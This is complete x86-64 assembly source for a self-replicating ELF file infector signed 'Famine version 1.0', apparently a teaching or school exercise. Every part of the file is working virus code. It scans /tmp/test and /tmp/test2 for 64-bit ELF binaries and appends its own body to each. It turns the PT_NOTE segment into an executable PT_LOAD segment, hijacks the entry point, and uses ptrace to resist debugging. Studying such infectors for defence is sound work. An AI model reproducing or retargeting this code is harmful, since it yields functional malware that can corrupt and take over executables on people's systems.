%define SYS_OPEN 2
%define SYS_CLOSE 3
%define SYS_FSTAT 5
%define SYS_LSEEK 8
%define SYS_PREAD64 17
%define SYS_PWRITE64 18
%define SYS_EXIT 60
%define SYS_GETCWD 79
%define SYS_CHDIR 80
%define SYS_PTRACE 101
%define SYS_SYNC 162
%define SYS_GETDENTS64 217

%define O_RDONLY 0
%define O_RDWR 2
%define BUF_SIZE 2560
%define CWD_BUF_SIZE 256
%define DT_REG 8
%define PT_LOAD 1
%define PT_NOTE 4
%define SEEK_END 2
%define PF_R 4
%define PF_W 2
%define PF_X 1
%define ELF_MAGIC_BYTES 0x464c457f
%define ELF64_FLAG 0x2
%define ELF64_EHDR_SIZE 64
%define SIGNATURE 0x42424242

    section .text
    global _start

_start:
    push rdx                        ; Save rdx to avoid segfault after infection is done
    push rsp                        ; Save original stack pointer to restore in the end
    sub rsp, 5000                   ; reserving 5000 bytes on the stack
    mov r15, rsp                    ; Save the 5000 stack bytes in r15

    mov byte [rsp + 3500], 0        ; Flag indicating first run

_getcwd:
    mov byte [r15 + 4900], 0        ; Set getcwd flag to failed by default
    mov rax, SYS_GETCWD             ; |
    lea rdi, [r15 + 4600]           ; |
    mov rsi, CWD_BUF_SIZE           ; \/
    syscall                         ; getcwd(stack + 4600, CWD_BUF_SIZE)
    cmp rax, 0
    je _prevent_debugging
    mov byte [r15 + 4900], 1        ; Set getcwd flag to 1 if the function succeeded

_prevent_debugging:
    mov rax, SYS_PTRACE             ; |
    xor rdi, rdi                    ; |
    xor rsi, rsi                    ; |
    xor rdx, rdx                    ; |
    xor r10, r10                    ; \/
    syscall                         ; ptrace(PTRACE_TRACEME, 0, NULL, NULL)
    cmp rax, 0
    js _cleanup                     ; cleanup if ptrace < 0

_chdir_test_dir:
    call _chdir                     ; Change directory to /tmp/test
    db `/tmp/test\0`

_chdir_test_dir2:
    call _chdir                     ; Change directory to /tmp/test2
    db `/tmp/test2\0`

_chdir:
    mov rax, SYS_CHDIR              ; |
    pop rdi                         ; \/
    syscall                         ; chdir("/tmp/test(2)")
    test rax, rax                   ;
    js _cleanup                     ; Cleanup if chdir < 0

    cmp byte [rsp + 3500], 1
    je _infect_test_2_dir           ; Infect /tmp/test2 if this is the second run

_infect_test_dir:
    call _infect_dir                ; Call infect with /tmp/test
    db `/tmp/test\0`

_infect_test_2_dir:
    call _infect_dir                ; Call infect with /tmp/test2
    db `/tmp/test2\0`

_infect_dir:
    _open_directory:
        pop rdi                                 ; |
        mov rax, SYS_OPEN                       ; |
        mov rsi, O_RDONLY                       ; |
        xor rdx, rdx                            ; \/
        syscall                                 ; (rax) fd = open("/tmp/test(2)", O_RDONLY, 0)
        cmp rax, 0
        jng _cleanup                            ; Exit if fd <= 0
        mov qword [r15 + 4000], rax             ; Save directory fd in stack + 4000

    _read_directory:
        mov rdi, qword [r15 + 4000]             ; |
        mov rax, SYS_GETDENTS64                 ; |
        lea rsi, [r15 + 400]                    ; |
        mov rdx, BUF_SIZE                       ; \/
        syscall                                 ; getdents64(directory_fd, stack + 400, BUF_SIZE)
        cmp rax, 0
        jng _close_directory                    ; Close directory if error (-1) or read is done (0)
        mov qword [r15 + 350], rax              ; Save bytes_read in stack + 350
        xor rcx, rcx                            ; index = 0

        _read_dirent:
            push rcx                            ; Save the index since rcx can be changed by syscalls
            cmp byte [rcx + r15 + 418], DT_REG  ; Check if d->d_type is a file
            jne _continue                       ; If not, continue to the next dirent struct

        _open_file:
            mov rax, SYS_OPEN                   ; |
            lea rdi, [rcx + r15 + 419]          ; |
            mov rsi, O_RDWR                     ; |
            xor rdx, rdx                        ; \/
            syscall                             ; open(dirent.d_name, O_RDWR, 0)
            cmp rax, 0                          ; fd <= 0
            jng _continue                       ; Continue if file can't be opened
            mov qword [r15 + 4500], rax         ; Save file fd in stack + 4500

        _read_ehdr:
            mov rax, SYS_PREAD64                ; |
            mov rdi, qword [r15 + 4500]         ; |
            lea rsi, [r15 + 144]                ; |
            mov rdx, ELF64_EHDR_SIZE            ; |
            xor r10, r10                        ; \/
            syscall                             ; pread64(file_fd, stack + 144, ELF64_EHDR_SIZE, 0)
            cmp rax, 0
            jng _close_file                     ; Close and continue to next file if pread64 <= 0

        _is_elf64:
            cmp dword [r15 + 144], ELF_MAGIC_BYTES
            jne _close_file                     ; Close if file doesn't start with the ELF magic bytes
            cmp byte [r15 + 148], ELF64_FLAG
            jne _close_file                     ; Close if file is not 64 bit

        _is_infected:
            cmp dword [r15 + 152], SIGNATURE
            je _close_file                      ; Close if file is already infected

        _init_phdr_loop:
            mov r8, [r15 + 176]                 ; Get ehdr.e_phoff
            xor r12, r12                        ; Set loop counter to 0
            xor r13, r13                        ; Used later for PT_NOTE phdr file offset

        _phdr_loop:
            mov rax, SYS_PREAD64                ; |
            mov rdi, qword [r15 + 4500]         ; |
            lea rsi, [r15 + 208]                ; |
            mov dx, word [r15 + 198]            ; |
            mov r10, r8                         ; \/
            syscall                             ; pread64(file_fd, stack + 208, ehdr.e_phentsize, ehdr.e_phoff)
            cmp rax, 0
            jng _close_file                     ; Close and continue to next file if pread64 <= 0

        _is_pt_note:
            cmp byte [r15 + 208], PT_NOTE
            je _infect                          ; Start infection if phdr type is PT_NOTE

            inc r12                             ; Increase counter
            cmp r12w, word [r15 + 200]
            je _close_file                      ; Close file if counter == ehdr.e_phnum

            add r8w, word [r15 + 198]           ; Increase offset with ehdr.e_phentsize
            jmp _phdr_loop                      ; Loop back for the next phdr

        _infect:
            _save_phdr_offset:
                mov ax, r12w                    ; Get counter
                mov dx, word [r15 + 198]        ; Get ehdr.e_phentsize
                imul dx                         ; counter * ehdr.e_phentsize
                mov r13w, ax                    ; Save result in r13
                add r13, [r15 + 176]            ; Increase by ehdr.e_phoff

            _get_filesize:
                mov rax, SYS_FSTAT              ; |
                mov rdi, qword [r15 + 4500]     ; |
                mov rsi, r15                    ; \/
                syscall                         ; fstat(file_fd, stack)
                test rax, rax
                js _close_file                  ; Close file if fstat < 0

            _set_fd_to_eof:
                mov rax, SYS_LSEEK              ; |
                mov rdi, qword [r15 + 4500]     ; |
                xor rsi, rsi                    ; |
                mov rdx, SEEK_END               ; \/
                syscall                         ; lseek(file_fd, 0, SEEK_END)
                cmp rax, 0xffffffffffffffff
                je _close_file                  ; close if lseek == (off_t)-1

                push rax                        ; Save filesize

            _append_payload:
                call _delta                     ; Push address of next instruction onto stack
                _delta:
                    pop rbp
                    sub rbp, _delta             ; Get memory address of the payload during runtime

                mov rdi, qword [r15 + 4500]     ; |
                lea rsi, [rbp + _start]         ; |
                mov rdx, _end - _start          ; |
                mov r10, rax                    ; |
                mov rax, SYS_PWRITE64           ; \/
                syscall                         ; pwrite64(file_fd, _start runtime address, payload_size, filesize)
                cmp rax, 0
                jng _close_file                 ; Close if pwrite64 <= 0

            _update_phdr:
                mov dword [r15 + 208], PT_LOAD              ; Change phdr.p_type from PT_NOTE to PT_LOAD
                mov dword [r15 + 212], PF_R | PF_W | PF_X   ; Change phdr.p_flags from R to RWE
                pop rax                                     ; Get filesize
                mov [r15 + 216], rax                        ; Set phdr.p_offset to filesize
                mov r14, [r15 + 48]                         ; Get stat.st_size
                add r14, 0xc000000                          ; Increase by a lot to not overlap with an existing segment
                mov [r15 + 224], r14                        ; Change phdr.p_vaddr to (stat.st_size + 0xc000000)
                add qword [r15 + 240], _end - _start + 5    ; Add virus size to phdr.p_filesz +5 for the jmp to the og entrypoint
                add qword [r15 + 248], _end - _start + 5    ; Add virus size to phdr.p_memsz  +5 for the jmp to the og entrypoint

            _write_updated_phdr:
                mov rax, SYS_PWRITE64                       ; |
                mov rdi, qword [r15 + 4500]                 ; |
                lea rsi, [r15 + 208]                        ; |
                mov dx, word [r15 + 198]                    ; |
                mov r10, r13                                ; \/
                syscall                                     ; pwrite64(file_fd, patched_phdr, phentsize, phdr_file_offset)
                cmp rax, 0
                jng _close_file                             ; Close if pwrite64 <= 0

            _update_ehdr:
                mov r13, [r15 + 168]                        ; Save the previous e_entry
                mov [r15 + 168], r14                        ; Set e_entry to p_vaddr (st_size + 0xc000000)
                mov r14, SIGNATURE                          ; Get the signature
                mov [r15 + 152], r14                        ; Place the signature in the ehdr padding bytes

            _write_updated_ehdr:
                mov rax, SYS_PWRITE64                       ; |
                mov rdi, qword [r15 + 4500]                 ; |
                lea rsi, [r15 + 144]                        ; |
                mov dx, word [r15 + 196]                    ; |
                xor r10, r10                                ; \/
                syscall                                     ; pwrite64(file_fd, patched_ehdr, ehsize, 0)
                cmp rax, 0
                jng _close_file                             ; Close if pwrite64 <= 0

            _get_new_filesize:
                mov rax, SYS_LSEEK                          ; |
                mov rdi, qword [r15 + 4500]                 ; |
                xor rsi, rsi                                ; |
                mov rdx, SEEK_END                           ; \/
                syscall                                     ; lseek(file_fd, 0, SEEK_END)
                cmp rax, 0xffffffffffffffff
                je _close_file                              ; close if lseek == (off_t)-1

            _calculate_jmp:
                mov rdx, [r15 + 224]                        ; Get p_vaddr
                add rdx, 5                                  ; 1 for the jmp instruction, 4 for the jmp address
                sub r13, rdx                                ; Subtract patched vaddr + jmp from original entry
                sub r13, _end - _start                      ; Subtract virus size
                mov byte [r15 + 300], 0xe9                  ; Jmp instruction in machine code
                mov dword [r15 + 301], r13d                 ; Calculated jmp address

            _write_patched_jmp:
                mov rdi, qword [r15 + 4500]                 ; |
                lea rsi, [r15 + 300]                        ; |
                mov rdx, 5                                  ; | jmp instruction + 4 byte address
                mov r10, rax                                ; |
                mov rax, SYS_PWRITE64                       ; \/
                syscall                                     ; pwrite64(file_fd, jmp instruction + address, 5, filesize)
                cmp rax, 0
                jng _close_file                             ; Close if pwrite64 <= 0

            _sync_file_changes:
                mov rax, SYS_SYNC                           ; \/
                syscall                                     ; sync()

        _close_file:
            mov rax, SYS_CLOSE                  ; |
            mov rdi, qword [r15 + 4500]         ; \/
            syscall                             ; close(file_fd)

        _continue:
            pop rcx                             ; Restore index
            add cx, word [rcx + r15 + 416]      ; Add the dirent struct size to index
            cmp rcx, qword [r15 + 350]          ; Was this the last dirent?
            jl _read_dirent                     ; If not, parse the next dirent

        jmp _read_directory                     ; Keep reading the directory

    _close_directory:
        mov rax, SYS_CLOSE                      ; |
        mov rdi, qword [r15 + 4000]             ; \/
        syscall                                 ; close(directory_fd)

    cmp byte [rsp + 3500], 1                    ; Check if /tmp/test2 has been infected
    je _cleanup                                 ; Cleanup and exit
    mov byte [rsp + 3500], 1                    ; Set the last run flag
    jmp _chdir_test_dir2                        ; Change directory to /tmp/test2

_signature:
    db 0x0, "Famine version 1.0 (c)oded by novan-ve", 0x0

_cleanup:
    _change_directory_back:
        cmp byte [rsp + 4900], 0        ; Check if getcwd() from the beginning failed
        je _cleanup_stack               ; If so, skip changing directory

        mov rax, SYS_CHDIR              ; |
        lea rdi, [rsp + 4600]           ; \/
        syscall                         ; chdir(original_directory)

    _cleanup_stack:
        add rsp, 5000                   ; Restore stack
        pop rsp
        pop rdx

_end:
    mov rax, SYS_EXIT               ; |
    xor rdi, rdi                    ; \/
    syscall                         ; exit(0)
